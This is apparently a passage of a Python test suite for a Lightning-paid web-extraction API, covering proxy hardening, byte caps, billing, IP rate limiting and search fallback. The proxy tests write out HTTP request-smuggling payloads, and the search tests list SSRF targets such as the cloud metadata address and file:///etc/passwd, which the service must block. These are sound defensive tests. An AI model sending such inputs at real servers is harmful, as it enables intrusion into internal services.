        schema = client.get("/openapi.json").json()
    expected = _expected_discovery_links()
    for response in (paid, topup):
        assert response.status_code == 402
        discovery = response.json()["discovery"]
        assert discovery == expected
        for key in ("l402_discovery", "x402_discovery", "pricing"):
            assert discovery[key] == expected[key]
    discovery_properties = (
        schema["paths"]["/v1/extract-metadata"]["post"]["responses"]["402"]["content"]["application/json"]
        ["schema"]["properties"]["discovery"]["properties"]
    )
    assert set(discovery_properties) == set(expected)


def test_models_endpoints_expose_all_five_tools_for_openai_routers(tmp_path: Path) -> None:
    settings = make_settings(tmp_path)
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    now = int(time.time())
    with TestClient(app) as client:
        models = client.get("/v1/models")
        alias = client.get("/api/models")
    assert models.status_code == 200 and alias.status_code == 200
    models_data = models.json()
    alias_data = alias.json()
    assert models.headers["cache-control"] == "no-store"
    assert models_data["object"] == alias_data["object"]
    assert len(models_data["data"]) == len(alias_data["data"])
    for entry_a, entry_b in zip(models_data["data"], alias_data["data"]):
        assert {k: v for k, v in entry_a.items() if k != "created"} == {
            k: v for k, v in entry_b.items() if k != "created"
        }
        assert abs(entry_a["created"] - entry_b["created"]) <= 2
    data = models_data
    assert data["object"] == "list"
    entries = data["data"]
    assert len(entries) == 27
    by_id = {entry["id"]: entry for entry in entries}
    expected = {
        "render_extract": ("/v1/render-extract", 35),
        "dns_ssl_audit": ("/v1/dns-ssl-audit", 15),
        "pdf_to_markdown": ("/v1/pdf-to-markdown", 10),
        "site_report": ("/v1/site-report", 50),
        "screenshot_pdf": ("/v1/screenshot-pdf", 50),
        "webhook_box": ("/v1/webhook-box", 20),
        "clean_markdown": ("/v1/clean-markdown", 10),
        "extract_metadata": ("/v1/extract-metadata", 5),
        "web_search": ("/v1/web-search", 20),
        "fix_lookup": ("/v1/fix-lookup", 10),
        "agent_reputation": ("/v1/agent-reputation", 10),
        "vault_put": ("/v1/vault/put", 5),
        "pipeline": ("/v1/pipeline", 75),
        "watch": ("/v1/watch", 50),
        "batch_markdown": ("/v1/batch-markdown", 40),
        "report_share": ("/v1/report/share", 15),
        "structured_extract": ("/v1/structured-extract", 25),
        "semantic_diff": ("/v1/diff", 20),
        "diff_monitor": ("/v1/diff-monitor", 20),
        "llms_audit": ("/v1/llms-audit", 30),
        "attestation_diff": ("/v1/attestation/diff", 20),
        "fact_verify": ("/v1/fact-verify", 25),
        "llms_generate": ("/v1/llms-generate", 40),
        "site_map_extract": ("/v1/site-map-extract", 60),
        "price_watch": ("/v1/price-watch", 30),
        "workflow": ("/v1/workflow", 20),
        "table_extract": ("/v1/table-extract", 20),
    }
    assert set(by_id) == set(expected)
    for tool_id, (path, price) in expected.items():
        entry = by_id[tool_id]
        assert entry["object"] == "model"
        assert entry["owned_by"] == "satsforge-labs"
        assert entry["endpoint"] == f"{PUBLIC_BASE}{path}"
        assert entry["price_sats"] == price
        assert isinstance(entry["created"], int)
        assert abs(entry["created"] - now) <= 2


async def test_plain_http_proxy_blocks_keepalive_pipelining_and_host_smuggling() -> None:
    table = {"public.test": ["93.184.216.34"]}
    proxy = SafeBrowserProxy(make_resolver({}, mutable=table), connect_timeout=1.0)
    port = await proxy.start()
    opened: list[tuple[str, int]] = []

    class RecordingWriter:
        def __init__(self) -> None:
            self.data = bytearray()
            self.closed = False

        def write(self, chunk: bytes) -> None:
            self.data.extend(chunk)

        async def drain(self) -> None:
            return None

        def close(self) -> None:
            self.closed = True

    upstream_writer = RecordingWriter()
    raw_response = b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nhello"

    async def fake_upstream(ip: str, upstream_port: int) -> tuple[asyncio.StreamReader, Any]:
        opened.append((ip, upstream_port))
        reader = asyncio.StreamReader()
        reader.feed_data(raw_response)
        # No EOF on purpose: the proxy must stop after Content-Length and close the socket.
        return reader, upstream_writer

    proxy._open_upstream = fake_upstream  # type: ignore[method-assign]
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            smuggled = (
                "GET http://public.test/first HTTP/1.1\r\n"
                "Host: spoofed.internal\r\n"
                "Connection: keep-alive, X-Remove-Me\r\n"
                "X-Remove-Me: secret\r\n"
                "Proxy-Connection: keep-alive\r\n"
                "Proxy-Authorization: Basic c2VjcmV0\r\n"
                "X-Keep: yes\r\n\r\n"
                "GET http://127.0.0.1/secret HTTP/1.1\r\n"
                "Host: 127.0.0.1\r\n\r\n"
            ).encode("latin-1")
            writer.write(smuggled)
            await writer.drain()
            data = await asyncio.wait_for(reader.read(), timeout=2.0)
        finally:
            writer.close()
        expected = b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: close\r\n\r\nhello"
        assert data == expected
        assert opened == [("93.184.216.34", 80)]
        forwarded = bytes(upstream_writer.data)
        assert forwarded.startswith(b"GET /first HTTP/1.1\r\n")
        assert forwarded.count(b"GET ") == 1
        assert b"/secret" not in forwarded and b"127.0.0.1" not in forwarded
        assert b"Host: public.test\r\n" in forwarded
        assert b"spoofed.internal" not in forwarded
        assert b"Connection: close\r\n" in forwarded
        assert b"keep-alive" not in forwarded.lower()
        assert b"Proxy-Connection" not in forwarded and b"Proxy-Authorization" not in forwarded
        assert b"X-Remove-Me" not in forwarded
        assert b"X-Keep: yes\r\n" in forwarded
        assert upstream_writer.closed is True

        # Conflicting framing headers (Content-Length + Transfer-Encoding) are rejected.
        opened.clear()
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(
                b"POST http://public.test/smuggle HTTP/1.1\r\nHost: public.test\r\n"
                b"Content-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n"
            )
            await writer.drain()
            data = await asyncio.wait_for(reader.read(), timeout=2.0)
        finally:
            writer.close()
        assert b" 400 " in data[:20] and opened == []
    finally:
        await proxy.close()


async def test_plain_http_proxy_forwards_chunked_response_and_post_body_then_closes() -> None:
    table = {"public.test": ["93.184.216.34"]}
    proxy = SafeBrowserProxy(make_resolver({}, mutable=table), connect_timeout=1.0)
    port = await proxy.start()
    opened: list[tuple[str, int]] = []

    class RecordingWriter:
        def __init__(self) -> None:
            self.data = bytearray()
            self.closed = False

        def write(self, chunk: bytes) -> None:
            self.data.extend(chunk)

        async def drain(self) -> None:
            return None

        def close(self) -> None:
            self.closed = True

    upstream_writer = RecordingWriter()
    raw_response = (
        b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n"
        b"5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n"
    )

    async def fake_upstream(ip: str, upstream_port: int) -> tuple[asyncio.StreamReader, Any]:
        opened.append((ip, upstream_port))
        reader = asyncio.StreamReader()
        reader.feed_data(raw_response)
        return reader, upstream_writer

    proxy._open_upstream = fake_upstream  # type: ignore[method-assign]
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(
                b"POST http://public.test/submit HTTP/1.1\r\nHost: public.test\r\n"
                b"Content-Length: 7\r\nX-Keep: 1\r\n\r\npayload"
            )
            await writer.drain()
            data = await asyncio.wait_for(reader.read(), timeout=2.0)
        finally:
            writer.close()
        expected = (
            b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
            b"5\r\nhello\r\n6\r\n world\r\n0\r\n\r\n"
        )
        assert data == expected
        assert opened == [("93.184.216.34", 80)]
        forwarded = bytes(upstream_writer.data)
        assert forwarded.endswith(b"\r\n\r\npayload")
        assert b"Connection: close\r\n" in forwarded
        assert upstream_writer.closed is True
    finally:
        await proxy.close()


async def test_proxy_session_byte_cap_aborts_plain_http_and_connect_sessions() -> None:
    table = {"public.test": ["93.184.216.34"]}
    resolver = make_resolver({}, mutable=table)

    class RecordingWriter:
        def __init__(self) -> None:
            self.data = bytearray()
            self.closed = False

        def write(self, chunk: bytes) -> None:
            self.data.extend(chunk)

        async def drain(self) -> None:
            return None

        def close(self) -> None:
            self.closed = True

    # Plain HTTP: the response body is cut off as soon as the session cap is exceeded.
    proxy = SafeBrowserProxy(resolver, connect_timeout=1.0, max_session_bytes=200)
    port = await proxy.start()
    upstream_writer = RecordingWriter()
    response_head = b"HTTP/1.1 200 OK\r\nContent-Length: 500\r\n\r\n"

    async def fake_upstream(ip: str, upstream_port: int) -> tuple[asyncio.StreamReader, Any]:
        reader = asyncio.StreamReader()
        reader.feed_data(response_head + b"A" * 500)
        return reader, upstream_writer

    proxy._open_upstream = fake_upstream  # type: ignore[method-assign]
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(b"GET http://public.test/big HTTP/1.1\r\nHost: public.test\r\n\r\n")
            await writer.drain()
            data = await asyncio.wait_for(reader.read(), timeout=2.0)
        finally:
            writer.close()
        assert proxy.exceeded is True
        assert proxy.bytes_relayed > 200
        assert b"Connection: close\r\n\r\n" in data
        body = data.split(b"\r\n\r\n", 1)[1]
        assert len(body) < 500
        assert upstream_writer.closed is True
    finally:
        await proxy.close()

    # CONNECT tunnel: bytes count in both directions and the tunnel closes immediately.
    proxy2 = SafeBrowserProxy(resolver, connect_timeout=1.0, max_session_bytes=50)
    port2 = await proxy2.start()
    tunnel_writer = RecordingWriter()

    async def fake_tunnel(ip: str, upstream_port: int) -> tuple[asyncio.StreamReader, Any]:
        reader = asyncio.StreamReader()
        reader.feed_data(b"B" * 400)
        return reader, tunnel_writer

    proxy2._open_upstream = fake_tunnel  # type: ignore[method-assign]
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", port2)
        try:
            writer.write(b"CONNECT public.test:443 HTTP/1.1\r\nHost: public.test:443\r\n\r\n")
            await writer.drain()
            data = await asyncio.wait_for(reader.read(), timeout=2.0)
        finally:
            writer.close()
        assert data == b"HTTP/1.1 200 Connection Established\r\n\r\n"
        assert proxy2.exceeded is True
        assert proxy2.bytes_relayed > 50
        assert tunnel_writer.closed is True
    finally:
        await proxy2.close()


async def test_renderer_aborts_media_and_rejects_byte_cap_exhausted_sessions(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"], "cdn.test": ["93.184.216.35"]}
    harness = FakePlaywrightHarness({"html": JS_RENDERED_HTML})
    renderer = PlaywrightRenderer(
        make_settings(tmp_path, render_max_session_bytes=100),
        make_resolver({}, mutable=table),
        playwright_factory=harness.factory,
    )
    try:
        await renderer.render("https://public.test/app")
        route_handler = harness.routes["**/*"]
        for url, resource_type in (
            ("https://cdn.test/movie.mp4", "media"),
            ("https://cdn.test/movie.mp4", "fetch"),
            ("https://cdn.test/stream.m3u8", "xhr"),
            ("https://cdn.test/stream.mpd", "other"),
            ("https://cdn.test/app.js", "media"),
            ("https://cdn.test/audio.mp3", "fetch"),
        ):
            route = FakePlaywrightRoute(url, resource_type)
            await route_handler(route)
            assert route.continued is False and route.aborted == "blockedbyclient", (url, resource_type)
        # TypeScript and media-like extensions on scripts, documents and non-media requests are allowed.
        for url, resource_type in (
            ("https://cdn.test/app.js", "script"),
            ("https://cdn.test/audio.mp3", "script"),
            ("https://cdn.test/docs.ts", "document"),
            ("https://cdn.test/page.mp4", "document"),
            ("https://cdn.test/segment.ts", "fetch"),
            ("https://cdn.test/segment.ts", "script"),
            ("https://cdn.test/segment.ts", "xhr"),
        ):
            route = FakePlaywrightRoute(url, resource_type)
            await route_handler(route)
            assert route.continued is True and route.aborted is None, (url, resource_type)
    finally:
        await renderer.close()

    # A session over the proxy byte cap surfaces as a clean upstream error.
    created: list[SafeBrowserProxy] = []

    def proxy_factory(resolver: SafeResolver) -> SafeBrowserProxy:
        proxy = SafeBrowserProxy(resolver, connect_timeout=1.0, max_session_bytes=100)
        created.append(proxy)
        return proxy

    def on_goto(page: Any, harness_obj: Any) -> None:
        created[-1]._account(10_000)

    cap_harness = FakePlaywrightHarness({"on_goto": on_goto})
    cap_renderer = PlaywrightRenderer(
        make_settings(tmp_path, render_max_session_bytes=100),
        make_resolver({}, mutable=table),
        playwright_factory=cap_harness.factory,
        proxy_factory=proxy_factory,
    )
    try:
        with pytest.raises(UpstreamTooLargeError) as exc_info:
            await cap_renderer.render("https://public.test/app")
        assert "byte limit" in exc_info.value.message
        assert created[-1].exceeded is True
        assert cap_harness.closed_context is True
    finally:
        await cap_renderer.close()

    # When Chromium drops the connection because of the cap, it is still mapped to the cap error.
    created2: list[SafeBrowserProxy] = []

    def proxy_factory2(resolver: SafeResolver) -> SafeBrowserProxy:
        proxy = SafeBrowserProxy(resolver, connect_timeout=1.0, max_session_bytes=100)
        created2.append(proxy)
        return proxy

    def on_goto2(page: Any, harness_obj: Any) -> None:
        created2[-1]._account(10_000)

    cap_harness2 = FakePlaywrightHarness({"on_goto": on_goto2, "goto_error": RuntimeError("net::ERR_EMPTY_RESPONSE")})
    cap_renderer2 = PlaywrightRenderer(
        make_settings(tmp_path, render_max_session_bytes=100),
        make_resolver({}, mutable=table),
        playwright_factory=cap_harness2.factory,
        proxy_factory=proxy_factory2,
    )
    try:
        with pytest.raises(UpstreamTooLargeError):
            await cap_renderer2.render("https://public.test/app")
        assert created2[-1].exceeded is True
    finally:
        await cap_renderer2.close()


def test_render_byte_cap_and_media_protection_preserve_fair_billing(tmp_path: Path) -> None:
    table = {"public.test": ["93.184.216.34"]}
    exceed = [True]

    def setup(settings_dir: Path) -> tuple[Any, FakePlaywrightHarness]:
        settings = make_settings(settings_dir, free_calls_per_window=1, render_max_session_bytes=100)
        proxies: list[SafeBrowserProxy] = []

        def proxy_factory(resolver: SafeResolver) -> SafeBrowserProxy:
            proxy = SafeBrowserProxy(resolver, connect_timeout=1.0, max_session_bytes=100)
            proxies.append(proxy)
            return proxy

        def on_goto(page: Any, harness_obj: Any) -> None:
            if exceed[0]:
                proxies[-1]._account(10_000)

        harness = FakePlaywrightHarness({"on_goto": on_goto})
        renderer = PlaywrightRenderer(
            settings, make_resolver({}, mutable=table), playwright_factory=harness.factory, proxy_factory=proxy_factory
        )
        return make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor(), renderer=renderer), harness

    payload = {"url": "https://public.test/app", "selectors": {"title": "h1"}}

    # Render is always paid; an over-budget render leaves the single-use token unused.
    app, harness = setup(tmp_path / "free")
    with TestClient(app) as client:
        unauth = client.post("/v1/render-extract", json=payload)
        assert unauth.status_code == 402 and unauth.json()["reason"] == "missing_authorization"
        challenge = request_challenge(client, "/v1/render-extract", payload)
        failed = client.post("/v1/render-extract", json=payload, headers=auth_headers(challenge))
        assert failed.status_code == 502
        assert failed.json()["error"] == "upstream_too_large"
        assert db_rows(tmp_path / "free", "SELECT * FROM free_calls WHERE status = 'used'") == []
        assert app.state.store.total_sats == 0
        exceed[0] = False
        ok = client.post("/v1/render-extract", json=payload, headers=auth_headers(challenge))
        assert ok.status_code == 200, ok.text
        assert ok.headers["x-l402-paid-sats"] == "35"
        assert app.state.store.total_sats == 35
    # FastAPI lifespan shutdown closed the pooled browser cleanly.
    assert harness.exited is True and harness.closed_browser is True

    # Prepaid credit and single-use tokens are not charged on over-budget renders.
    exceed[0] = True
    app2, harness2 = setup(tmp_path / "prepaid")
    with TestClient(app2) as client:
        topup_challenge = request_challenge(client, "/v1/topup", {"amount_sats": 100})
        activated = client.post(
            "/v1/topup", json={"amount_sats": 100}, headers=auth_headers(topup_challenge)
        )
        assert activated.status_code == 200 and activated.json()["balance_sats"] == 100
        payment_id = macaroon_payment_id(topup_challenge)
        failed = client.post("/v1/render-extract", json=payload, headers=auth_headers(topup_challenge))
        assert failed.status_code == 502 and failed.json()["error"] == "upstream_too_large"
        assert app2.state.store.prepaid_balance(payment_id) == 100
        exceed[0] = False
        ok = client.post("/v1/render-extract", json=payload, headers=auth_headers(topup_challenge))
        assert ok.status_code == 200, ok.text
        assert ok.headers["x-l402-balance-remaining"] == "65"
        assert app2.state.store.prepaid_balance(payment_id) == 65

        # Single-use token: an over-budget render releases the token; retry charges once.
        exceed[0] = True
        single_challenge = request_challenge(client, "/v1/render-extract", payload)
        failed_single = client.post(
            "/v1/render-extract", json=payload, headers=auth_headers(single_challenge)
        )
        assert failed_single.status_code == 502 and failed_single.json()["error"] == "upstream_too_large"
        assert app2.state.store.total_sats == 100
        assert app2.state.store.is_consumed(macaroon_payment_id(single_challenge)) is False
        exceed[0] = False
        retried = client.post(
            "/v1/render-extract", json=payload, headers=auth_headers(single_challenge)
        )
        assert retried.status_code == 200, retried.text
        assert retried.headers["x-l402-paid-sats"] == "35"
        assert app2.state.store.total_sats == 135
    assert harness2.exited is True and harness2.closed_browser is True


def test_ipv6_slash64_normalization_helpers_and_forwarded_headers() -> None:
    assert normalize_client_ip("203.0.113.7") == "203.0.113.7"
    assert normalize_client_ip("203.0.113.7:443") == "203.0.113.7"
    assert normalize_client_ip("2001:db8:abcd:12:1:2:3:4") == "2001:db8:abcd::/48"
    assert normalize_client_ip("2001:db8:abcd:12:ffff:ffff:ffff:ffff") == "2001:db8:abcd::/48"
    assert normalize_client_ip("2001:0db8:abcd:0012::1") == "2001:db8:abcd::/48"
    assert normalize_client_ip("2001:db8:abce:13::1") == "2001:db8:abce::/48"
    assert normalize_client_ip("[2001:db8:abcd:12::5]") == "2001:db8:abcd::/48"
    assert normalize_client_ip("[2001:db8:abcd:12::5]:443") == "2001:db8:abcd::/48"
    assert normalize_client_ip("::ffff:203.0.113.9") == "203.0.113.9"
    assert normalize_client_ip("unknown") is None and normalize_client_ip("") is None
    scope = {
        "type": "http",
        "headers": [(b"cf-connecting-ip", b"[2001:db8:abcd:12::9]:5555")],
        "client": ("10.0.0.1", 1234),
    }
    assert get_client_ip(
        scope, True, trusted_proxy_header="CF-Connecting-IP", trusted_proxy_ips="10.0.0.0/8"
    ) == "2001:db8:abcd::/48"
    scope_xff = {
        "type": "http",
        "headers": [(b"x-forwarded-for", b"203.0.113.1, [2001:db8:abcd:77::1]:443")],
        "client": ("10.0.0.1", 1234),
    }
    assert get_client_ip(scope_xff, True, trusted_proxy_ips="10.0.0.0/8") == "2001:db8:abcd::/48"
    # A valid X-Forwarded-For hop takes precedence over a client-supplied CF-Connecting-IP.
    scope_spoof = {
        "type": "http",
        "headers": [
            (b"x-forwarded-for", b"203.0.113.5, 2001:db8:abcd:31::1"),
            (b"cf-connecting-ip", b"198.51.100.9"),
        ],
        "client": ("10.0.0.1", 1234),
    }
    assert get_client_ip(scope_spoof, True, trusted_proxy_ips="10.0.0.0/8") == "2001:db8:abcd::/48"
    ipv4_scope = {
        "type": "http",
        "headers": [(b"x-forwarded-for", b"10.0.0.1, 203.0.113.7:8080")],
        "client": ("10.0.0.1", 1234),
    }
    assert get_client_ip(ipv4_scope, True, trusted_proxy_ips="10.0.0.0/8") == "203.0.113.7"
    # The same private peer is untrusted by default (loopback only).
    assert get_client_ip(ipv4_scope, True) == "10.0.0.1"
    untrusted = {
        "type": "http",
        "headers": [(b"cf-connecting-ip", b"203.0.113.8")],
        "client": ("198.51.100.4", 1234),
    }
    assert get_client_ip(untrusted, False) == "198.51.100.4"


def test_ipv6_slash64_shares_rate_limit_bucket_and_free_tier_store(tmp_path: Path) -> None:
    settings = make_settings(
        tmp_path / "rate",
        rate_limit_requests=2,
        rate_limit_window_seconds=60,
        trust_proxy_headers=True,
    )
    app = make_app(settings, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with TestClient(app, client=("127.0.0.1", 50000)) as client:
        ip_a = {"X-Forwarded-For": "203.0.113.99, 2001:db8:abcd:12::1"}
        same_prefix = {
            "X-Forwarded-For": "203.0.113.250, 2001:db8:abcd:12:ffff::9999",
            "CF-Connecting-IP": "198.51.100.55",
        }
        other_prefix = {"X-Forwarded-For": "2001:db8:abce:13::1"}
        assert client.get("/v1/topup", headers=ip_a).status_code == 200
        assert client.get("/v1/topup", headers=same_prefix).status_code == 200
        shared_limit = client.get(
            "/v1/topup",
            headers={
                "X-Forwarded-For": "203.0.113.7, [2001:db8:abcd:12::7]:443",
                "CF-Connecting-IP": "198.51.100.66",
            },
        )
        assert shared_limit.status_code == 429
        assert shared_limit.headers["x-ratelimit-remaining"] == "0"
        assert client.get("/v1/topup", headers=other_prefix).status_code == 200

        # IPv4 stays a /32 bucket: each address has its own limit.
        for ip in ("203.0.113.10", "203.0.113.10"):
            assert client.get("/v1/topup", headers={"X-Forwarded-For": ip}).status_code == 200
        assert client.get("/v1/topup", headers={"X-Forwarded-For": "203.0.113.10"}).status_code == 429
        assert client.get("/v1/topup", headers={"X-Forwarded-For": "203.0.113.11"}).status_code == 200

    # SQLite free-tier store normalizes IPv6 to /48 before storing or checking.
    folder = tmp_path / "store"
    store = StateStore(folder / "api_state.db", free_calls_per_window=1)
    store.initialize()
    try:
        assert store.reserve_free_call("2001:db8:abcd:20::1") is not None
        assert db_rows(folder, "SELECT client_ip FROM free_calls")[0]["client_ip"] == "2001:db8:abcd::/48"
        assert store.reserve_free_call("2001:db8:abcd:20::9999") is None
        assert store.reserve_free_call("2001:db8:abce:21::1") is not None
    finally:
        store.close()
    folder_v4 = tmp_path / "store_v4"
    store_v4 = StateStore(folder_v4 / "api_state.db", free_calls_per_window=1)
    store_v4.initialize()
    try:
        assert store_v4.reserve_free_call("203.0.113.5") is not None
        assert store_v4.reserve_free_call("203.0.113.6") is None
        assert store_v4.reserve_free_call("203.0.114.5") is not None
        assert store_v4.reserve_free_call("203.0.113.5") is None
    finally:
        store_v4.close()


async def test_alby_nwc_timeout_is_hard_closed_and_returns_503_without_leaking_url(
    tmp_path: Path, caplog: pytest.LogCaptureFixture
) -> None:
    secret = "f" * 64
    nwc_url = f"nostr+walletconnect://{'a' * 64}?relay=wss%3A%2F%2Frelay.example&secret={secret}"
    shutdown_events: list[str] = []

    class HangingClient:
        async def shutdown(self) -> None:
            shutdown_events.append("shutdown")

    class HangingNwc:
        async def make_invoice(self, request: Any) -> Any:
            await asyncio.Event().wait()

        async def lookup_invoice(self, request: Any) -> Any:
            await asyncio.Event().wait()

        def client(self) -> HangingClient:
            return HangingClient()

    class FakeUri:
        @staticmethod
        def parse(uri: str) -> str:
            return uri

    class FakeBuilder:
        def __init__(self, uri: Any) -> None:
            self.uri = uri

        def build(self) -> HangingNwc:
            return HangingNwc()

    class FakeSdk:
        NostrWalletConnectUri = FakeUri
        NostrWalletConnectBuilder = staticmethod(lambda uri: FakeBuilder(uri))
        MakeInvoiceRequest = staticmethod(lambda **kwargs: SimpleNamespace(**kwargs))
        LookupInvoiceRequest = staticmethod(lambda **kwargs: SimpleNamespace(**kwargs))

    backend = AlbyNwcBackend(nwc_url, sdk=FakeSdk, timeout_seconds=0.05)
    started = time.monotonic()
    with pytest.raises(LightningTimeoutError) as exc_info:
        await backend.create_invoice(amount_sats=10, memo="x", expiry_seconds=600)
    assert time.monotonic() - started < 1.0
    assert exc_info.value.reason == "lightning_backend_timeout"
    assert nwc_url not in str(exc_info.value) and secret not in str(exc_info.value)
    assert shutdown_events

    shutdown_events.clear()
    with pytest.raises(LightningTimeoutError) as lookup_exc:
        await backend.get_payment_status(TEST_PAYMENT_HASH)
    assert lookup_exc.value.reason == "lightning_backend_timeout"
    assert shutdown_events
    assert nwc_url not in str(lookup_exc.value) and secret not in str(lookup_exc.value)

    settings = make_prod_settings(
        tmp_path,
        lightning_provider="alby_nwc",
        alby_nwc_url=SecretStr(nwc_url),
        nwc_timeout_seconds=1.0,
    )
    api_backend = AlbyNwcBackend(nwc_url, sdk=FakeSdk, timeout_seconds=0.05)
    app = make_app(settings, lightning_backend=api_backend, fetcher=FakeFetcher(), auditor=FakeAuditor())
    with caplog.at_level(logging.WARNING):
        with TestClient(app) as client:
            response = client.post("/v1/clean-markdown", json={"url": "https://example.com/article"})
            assert response.status_code == 503
            data = response.json()
            assert data["error"] == "lightning_unavailable"
            assert data["reason"] == "lightning_backend_timeout"
            assert response.headers["retry-after"] == "5"
            assert response.headers["cache-control"] == "no-store"
            combined = response.text + str(dict(response.headers))
            assert nwc_url not in combined and secret not in combined
            assert "nostr+walletconnect" not in combined

            now = int(time.time())
            payment_id = uuid.uuid4().hex
            macaroon = make_macaroon(
                f"l402:{payment_id}",
                {
                    "kind": "prepaid",
                    "payment_id": payment_id,
                    "payment_hash": TEST_PAYMENT_HASH,
                    "amount_sats": "100",
                    "resource": "prepaid",
                    "expires_at": str(now + 3600),
                    "invoice_expires_at": str(now + 600),
                },
                demo_mode=False,
            )
            auth_header = {"Authorization": f"L402 {macaroon}:{TEST_PREIMAGE}"}
            topup = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_header)
            assert topup.status_code == 503
            assert topup.json()["reason"] == "lightning_backend_timeout"
            assert nwc_url not in topup.text and secret not in topup.text
            assert app.state.store.prepaid_status(payment_id) is None
            retry = client.post("/v1/topup", json={"amount_sats": 100}, headers=auth_header)
            assert retry.status_code == 503
            assert retry.json()["reason"] == "lightning_backend_timeout"
    assert nwc_url not in caplog.text and secret not in caplog.text
    assert "nostr+walletconnect" not in caplog.text


def test_search_auto_prefers_brave_and_filters_unsafe_results(tmp_path: Path) -> None:
    brave_key = "brave-secret-key-123"
    calls: list[tuple[str, str, dict[str, str], Any]] = []

    def api_handler(method: str, url: str, headers: dict[str, str], payload: Any) -> RawResponse:
        calls.append((method, url, headers, payload))
        return _search_json(
            200,
            {
                "web": {
                    "results": [
                        {"title": "Brave One", "url": "https://brave.example/one", "description": "First result"},
                        {"title": "Loopback", "url": "http://127.0.0.1/admin", "description": "blocked"},
                        {"title": "Metadata", "url": "http://169.254.169.254/latest/meta-data/", "description": "x"},
                        {"title": "Mapped", "url": "http://[::ffff:127.0.0.1]/", "description": "x"},
                        {"title": "File", "url": "file:///etc/passwd", "description": "x"},
                        {"title": "Brave Dup", "url": "https://brave.example/one", "description": "dup"},
                        {"title": "Brave Two", "url": "https://brave.example/two", "description": "Second result"},
                    ]
                }
            },
        )

    fetcher = ProviderFetcher(api_handler=api_handler, html=DDG_LITE_HTML)
    settings = make_settings(
        tmp_path,
        search_backend="auto",
        brave_search_api_key=SecretStr(brave_key),
        tavily_api_key=SecretStr("tavily-key"),
    )
    app = make_app(settings, fetcher=fetcher, auditor=FakeAuditor())
    payload = {"query": "bitcoin l402", "max_results": 5}
    with TestClient(app) as client:
        challenge = request_challenge(client, "/v1/web-search", payload)
        response = client.post("/v1/web-search", json=payload, headers=auth_headers(challenge))
    assert response.status_code == 200, response.text
    assert brave_key not in response.text
    data = response.json()
    assert data["backend"] == "brave"
    assert data["result_count"] == 2
    assert [item["url"] for item in data["results"]] == ["https://brave.example/one", "https://brave.example/two"]
    assert data["results"][0]["title"] == "Brave One" and data["results"][0]["snippet"] == "First result"
    assert [item["rank"] for item in data["results"]] == [1, 2]
    # Auto order is Tavily first. Here Tavily answers with a Brave-shaped body, which
    # is unusable for Tavily, so the service falls through to Brave and filters its URLs.
    assert len(calls) == 2 and len(fetcher.calls) == 0
    first_method, first_url, first_headers, first_payload = calls[0]
    assert first_method == "POST" and first_url == "https://api.tavily.com/search"
    assert first_headers["Authorization"] == "Bearer tavily-key"
    assert first_payload["api_key"] == "tavily-key" and first_payload["query"] == "bitcoin l402"
    method, url, headers, _payload = calls[1]
    assert method == "GET"
    assert url.startswith("https://api.search.brave.com/res/v1/web/search?")
    query = urllib.parse.parse_qs(urllib.parse.urlsplit(url).query)
    assert query["q"] == ["bitcoin l402"] and query["count"] == ["5"]
    assert headers["X-Subscription-Token"] == brave_key


async def test_search_auto_falls_back_across_providers_on_outages() -> None:
    brave_key = "brave-key-secret"
    tavily_key = "tavily-key-secret"

    # 1) Tavily 429 -> Brave 200 (Brave body filters unsafe result URLs).
    api_calls: list[tuple[str, str, dict[str, str], Any]] = []

    def handler_429(method: str, url: str, headers: dict[str, str], payload: Any) -> RawResponse:
        api_calls.append((method, url, headers, payload))
        if "tavily" in url:
            return _search_json(429, {"error": "rate limited"})
        return _search_json(
            200,
            {
                "web": {
                    "results": [
                        {"title": "Brave One", "url": "https://brave.example/one", "description": "Brave snippet"},
                        {"title": "Private", "url": "http://10.0.0.5/internal", "description": "blocked"},
                        {"title": "Brave Two", "url": "https://brave.example/two", "description": "Second"},
                    ]
                }
            },
        )

    fetcher = ProviderFetcher(api_handler=handler_429, html=DDG_LITE_HTML)
    service = WebSearchService(fetcher, backend="auto", brave_api_key=brave_key, tavily_api_key=tavily_key)
    hits, backend = await service.search_with_backend("l402 api", 5)
    assert backend == "brave"
    assert [hit.url for hit in hits] == ["https://brave.example/one", "https://brave.example/two"]
    assert hits[0].title == "Brave One" and hits[0].snippet == "Brave snippet"
    assert [call[0] for call in api_calls] == ["POST", "GET"]
    assert api_calls[0][1] == "https://api.tavily.com/search"
    assert "brave" in api_calls[1][1]
    assert api_calls[0][2]["Authorization"] == f"Bearer {tavily_key}"
    assert api_calls[0][3]["api_key"] == tavily_key
    assert api_calls[0][3]["query"] == "l402 api" and api_calls[0][3]["max_results"] == 5
    assert api_calls[1][2]["X-Subscription-Token"] == brave_key
    assert fetcher.calls == []

    # 1b) Tavily 200 is preferred over Brave when both keys are configured.
    def handler_tavily_ok(method: str, url: str, headers: dict[str, str], payload: Any) -> RawResponse:
        if "tavily" not in url:
            raise AssertionError("Brave must not be called when Tavily succeeds")
        return _search_json(
            200,
            {"results": [{"title": "Tavily One", "url": "https://tavily.example/one", "content": "Tavily snippet"}]},
        )

    preferred = WebSearchService(
        ProviderFetcher(api_handler=handler_tavily_ok),
        backend="auto",
        brave_api_key=brave_key,
        tavily_api_key=tavily_key,
    )
    hits1b, backend1b = await preferred.search_with_backend("l402 api", 5)
    assert backend1b == "tavily"
    assert [hit.url for hit in hits1b] == ["https://tavily.example/one"]

    # 2) Tavily network timeout + Brave 503 -> DuckDuckGo Lite.
    def handler_fail(method: str, url: str, headers: dict[str, str], payload: Any) -> Any:
        if "brave" in url:
            return _search_json(503, {})
